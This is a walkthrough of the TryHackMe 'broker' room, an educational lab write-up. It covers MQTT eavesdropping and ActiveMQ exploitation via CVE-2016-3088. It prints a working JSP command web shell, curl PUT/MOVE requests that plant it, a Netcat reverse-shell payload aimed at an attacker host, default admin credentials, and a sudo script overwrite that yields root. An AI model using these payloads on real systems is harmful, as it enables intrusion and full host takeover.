# broker

![74 broker](../assets/broker.jpg)

- **Room:** https://tryhackme.com/room/broker
- **Difficulty:** Medium
- **Duration:** 75 min
- **Type:** Boot2root / CTF — MQTT eavesdropping, Apache ActiveMQ exploitation (CVE-2016-3088), sudo misconfiguration
- **Creator:** ripcurlz and ms.geeky (per the room's closing text)
- **Official description:** "Paul and Max use a rather unconventional way to chat. They do not seem to know that eavesdropping is possible though..."

## Learning objectives

The room page states no formal learning objectives; the skills it exercises are:

- Scan a restricted high-port range and identify unusual services.
- Understand MQTT publish/subscribe and eavesdrop on a broker topic with an MQTT client.
- Exploit the Apache ActiveMQ Fileserver vulnerability CVE-2016-3088 (HTTP PUT + MOVE) to get remote code execution.
- Escalate privileges through a sudo rule that runs a user-writable Python script as root.

## Tools used

Nmap for the port scan; a web browser for the ActiveMQ admin console on port 8161; Eclipse Mosquitto's `mosquitto_sub` MQTT client to subscribe to the chat topic on port 1883; Gobuster (with an `Authorization` header) to enumerate the ActiveMQ web app and leak its install path; `curl` (or Burp Suite) to send the HTTP PUT/MOVE requests that plant a JSP web shell; Netcat for the reverse-shell listener; and `sudo -l` plus a text editor for the privilege-escalation script.

## Diagrams

### Attack chain at a glance

```mermaid
flowchart LR
    A[Nmap<br/>ports 1001-9999] --> B[1883 MQTT<br/>+ 8161 ActiveMQ]
    B --> C[Admin console<br/>default credentials]
    C --> D[Topics list<br/>secret_chat]
    D --> E[mosquitto_sub<br/>eavesdrop on chat]
    B --> F[CVE-2016-3088<br/>PUT + MOVE JSP shell]
    F --> G[Shell as<br/>activemq user]
    G --> H[flag.txt]
    G --> I[sudo: writable<br/>Python script as root]
    I --> J[root shell<br/>root.txt]
```

*Diagram: two independent wins from the same broker — read the chat over MQTT, then take the host through the ActiveMQ Fileserver flaw and a writable sudo script. Diagram created for this writeup.*

### MQTT publish/subscribe eavesdropping

```mermaid
flowchart TD
    P1[Paul<br/>publisher] -->|publishes to<br/>secret_chat| BR[ActiveMQ broker<br/>MQTT on 1883]
    P2[Max<br/>publisher] -->|publishes to<br/>secret_chat| BR
    BR -->|delivers to every<br/>subscriber| S1[Paul / Max<br/>subscribers]
    BR -->|no authentication<br/>on subscribe| S2[Attacker<br/>mosquitto_sub]
    S2 --> CHAT[Full chat contents<br/>incl. the videogame]
```

*Diagram: in MQTT the broker forwards each message to all subscribers of a topic — if subscribing needs no credentials, anyone who knows (or finds) the topic name reads the conversation. Diagram created for this writeup.*

## Methodology

### 1. Start the machine

Start the lab machine and wait for it to boot (the room warns it can take 6–10 minutes). Note the target IP.

**Answer — "Start the machine.": No answer needed — checkbox.**

### 2. Recon: scan the high ports

The room asks for a TCP scan of ports greater than 1000 and smaller than 10000, answers counting up:

```bash
nmap -sS -sC -sV -p1001-9999 <TARGET_IP>
```

Two ports are open:

- **1883** — MQTT
- **8161** — Apache ActiveMQ web console

That pairing is the whole story: Paul and Max are "chatting" through a message broker. The software they use is **ActiveMQ** (Apache ActiveMQ), whose broker also speaks MQTT.

**Answers: `1883,8161`; `ActiveMQ`.**

### 3. Eavesdrop on the chat over MQTT

MQTT is a lightweight publish/subscribe protocol built for IoT devices: publishers send messages to named *topics*, the broker forwards them to every subscriber of that topic, and the two sides never talk directly. The security consequence is that subscribing is reading — if the broker lets anyone subscribe, anyone can eavesdrop.

First find the topic name. Browse to the ActiveMQ console and log in with the default administrator credentials:

```text
http://<TARGET_IP>:8161/
```

Click "Manage ActiveMQ broker", authenticate (try the ActiveMQ defaults, `admin` / `admin`), and open the **Topics** section. Among the topics is one that stands out: **`secret_chat`**.

Now subscribe to it with Mosquitto's client. The `#` wildcard matches all sub-levels of the topic:

```bash
mosquitto_sub -t 'secret_chat/#' -h <TARGET_IP> -p 1883 -V mqttv31 --tls-version tlsv1.2
```

Leave it running and read the conversation as Paul and Max's messages arrive — including which videogame they are talking about. That game title is the answer to the third question; read it straight from the chat output in your own lab session (see the verification note below).

**Answer — videogame: Verify in lab — run the `mosquitto_sub` command above against your deployed machine and read the game name from the `secret_chat` messages.**

### 4. Foothold: CVE-2016-3088 in the ActiveMQ Fileserver

The same broker is old enough to be vulnerable to **CVE-2016-3088**: the ActiveMQ Fileserver web application (affected versions 5.0.0–5.13.x) lets an attacker upload a file with HTTP PUT and then relocate it with HTTP MOVE. A JSP shell uploaded to the Fileserver directory cannot execute there, so the trick is to MOVE it into a directory the web app does serve — `<activemq.home>/webapps/admin/`.

You need the exact install path first, because it contains the version number. Enumerate the web app with Gobuster, remembering the `Authorization` header (without it everything returns 401):

```bash
gobuster dir -u http://<TARGET_IP>:8161 -w /usr/share/wordlists/dirb/common.txt \
  -H "Authorization: Basic YWRtaW46YWRtaW4="
```

One of the enumerated endpoints reflects the server's system properties, including **`activemq.home`** — that is the full install path (of the form `.../apache-activemq-<version>`).

Prepare a minimal JSP command shell, `cmd.jsp`:

```jsp
<%@ page import="java.io.*" %>
<%
  String cmd = request.getParameter("cmd");
  if (cmd != null) {
    Process p = Runtime.getRuntime().exec(cmd);
    BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String line;
    while ((line = br.readLine()) != null) { out.println(line); }
  }
%>
```

Upload it to the Fileserver with PUT, then MOVE it into the admin webapp:

```bash
curl -u admin:admin -X PUT --data-binary @cmd.jsp \
  http://<TARGET_IP>:8161/fileserver/cmd.jsp

curl -u admin:admin -X MOVE \
  -H "Destination: file://<activemq.home>/webapps/admin/cmd.jsp" \
  http://<TARGET_IP>:8161/fileserver/cmd.jsp
```

Replace `<activemq.home>` with the exact path leaked earlier. The shell is now live at:

```text
http://<TARGET_IP>:8161/admin/cmd.jsp?cmd=id
```

Confirm command execution, start a Netcat listener, and send a reverse shell (URL-encode the spaces as `+` or `%20`; a Netcat one-liner survives encoding better than a Bash `/dev/tcp` one here):

```bash
nc -lvnp 4444
```

```text
http://<TARGET_IP>:8161/admin/cmd.jsp?cmd=nc+-e+/bin/bash+<ATTACKER_IP>+4444
```

The shell lands as the **`activemq`** service user. Locate and read the user flag:

```bash
id
find / -name flag.txt 2>/dev/null
cat <path-to-flag.txt>
```

**Answer — flag.txt: Verify in lab — after the reverse shell connects, run `find / -name flag.txt 2>/dev/null` and `cat` the file it finds; submit its exact contents.**

### 5. Privilege escalation: writable script run by sudo

Check what the `activemq` user may run as root:

```bash
sudo -l
```

The listing shows a Python script that `activemq` can run as root — and the script file itself is owned/writable by `activemq`. That combination is a straight line to root: whatever you write into the script executes with root privileges. Note the script's exact path and the exact sudo command from your own `sudo -l` output, back the script up if you like, then replace its contents:

```bash
cat <script-path-from-sudo-l>
printf 'import os\nos.system("/bin/bash")\n' > <script-path-from-sudo-l>
sudo <command-exactly-as-shown-in-sudo-l>
id
```

You should now have a root shell. Find and read the root flag:

```bash
find / -name root.txt 2>/dev/null
cat <path-to-root.txt>
```

**Answer — root.txt: Verify in lab — from the root shell, run `find / -name root.txt 2>/dev/null` and `cat` the file it finds; submit its exact contents.**

### 6. Feedback

The final task credits the room to ripcurlz and ms.geeky and invites feedback by email.

**Answer — "Read the above.": No answer needed — checkbox.**

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | Start the machine. | No answer needed — checkbox |
| 2 | Do a TCP portscan on all ports with port number greater than 1000 and smaller than 10000! Which TCP ports do you find to be open? (counting up) | `1883,8161` |
| 2 | What is the name of the software they use? | `ActiveMQ` |
| 2 | Which videogame are Paul and Max talking about? | Verify in lab — subscribe with `mosquitto_sub -t 'secret_chat/#' -h <TARGET_IP> -p 1883 -V mqttv31 --tls-version tlsv1.2` and read the game name from the chat messages |
| 2 | flag.txt | Verify in lab — from the `activemq` reverse shell, `find / -name flag.txt 2>/dev/null`, then `cat` that file |
| 2 | root.txt | Verify in lab — from the root shell, `find / -name root.txt 2>/dev/null`, then `cat` that file |
| 3 | Read the above. | No answer needed — checkbox |

Note: 7 entries (3 tasks) — 2 no-answer checkboxes, 2 published answers, and 3 "Verify in lab" values. Verification: the official room page at the URL above confirms the title `broker`, the description, the Paul-and-Max scenario, all seven questions in order, the 6–10 minute boot warning, and the closing credit to ripcurlz and ms.geeky; difficulty Medium and duration 75 min are from Bharat's completed-list card for this room (verified 2026-12-12); the fetched text states no formal learning objectives. Only one public text walkthrough of this room was found, so the methodology rests on it plus the official page; its screenshots (not readable as text) are the only place the videogame name, both flag values, the exact sudo script path, and the exact `activemq.home` path appear, which is why those are marked "Verify in lab" with the exact retrieval method instead of being guessed. Caveats from that single source: the port answer's exact format (comma with or without a space) is unpublished — `1883,8161` follows the "counting up" instruction, try `1883, 8161` if rejected; the software answer may be accepted as `ActiveMQ` or `Apache ActiveMQ` — the table uses the short form the console itself displays; the walkthrough says default credentials log in as admin without printing them in text, so `admin`/`admin` is the standard ActiveMQ default to try first, not a confirmed room value; and the walkthrough credits the room to M0N573R777 and ripcurlz, while the room's own closing text credits ripcurlz and ms.geeky — the table header follows the room page. Do not confuse this room with the Hack The Box machine also named Broker (CVE-2023-46604, sudo nginx) — different platform, different chain; this room's ActiveMQ flaw is CVE-2016-3088.

## Key takeaways

- **Subscribing is eavesdropping in MQTT** — a broker forwards topic messages to every subscriber, so an unauthenticated `secret_chat` topic is a public chat room no matter what its name says.
- **Default credentials unlock the map** — the ActiveMQ console's Topics list, reached with default admin credentials, handed over the exact topic name needed for the MQTT side.
- **Upload + MOVE = code execution (CVE-2016-3088)** — the Fileserver flaw is two harmless-looking HTTP verbs chained: PUT plants the JSP where it cannot run, MOVE relocates it into `webapps/admin` where it can.
- **Leaked paths make exploits precise** — the reflected `activemq.home` property supplied the versioned install path the MOVE destination required; enumeration endpoints that echo system properties are gold.
- **A writable file in a sudo rule is root** — if a low-privilege user can edit a script that sudo runs as root, the script's contents are effectively root commands.
- **One service, two failures** — the same neglected broker leaked the conversation and gave up the host; patching and credential hygiene on messaging infrastructure matter as much as on web servers.

## Sources

- Official room: https://tryhackme.com/room/broker
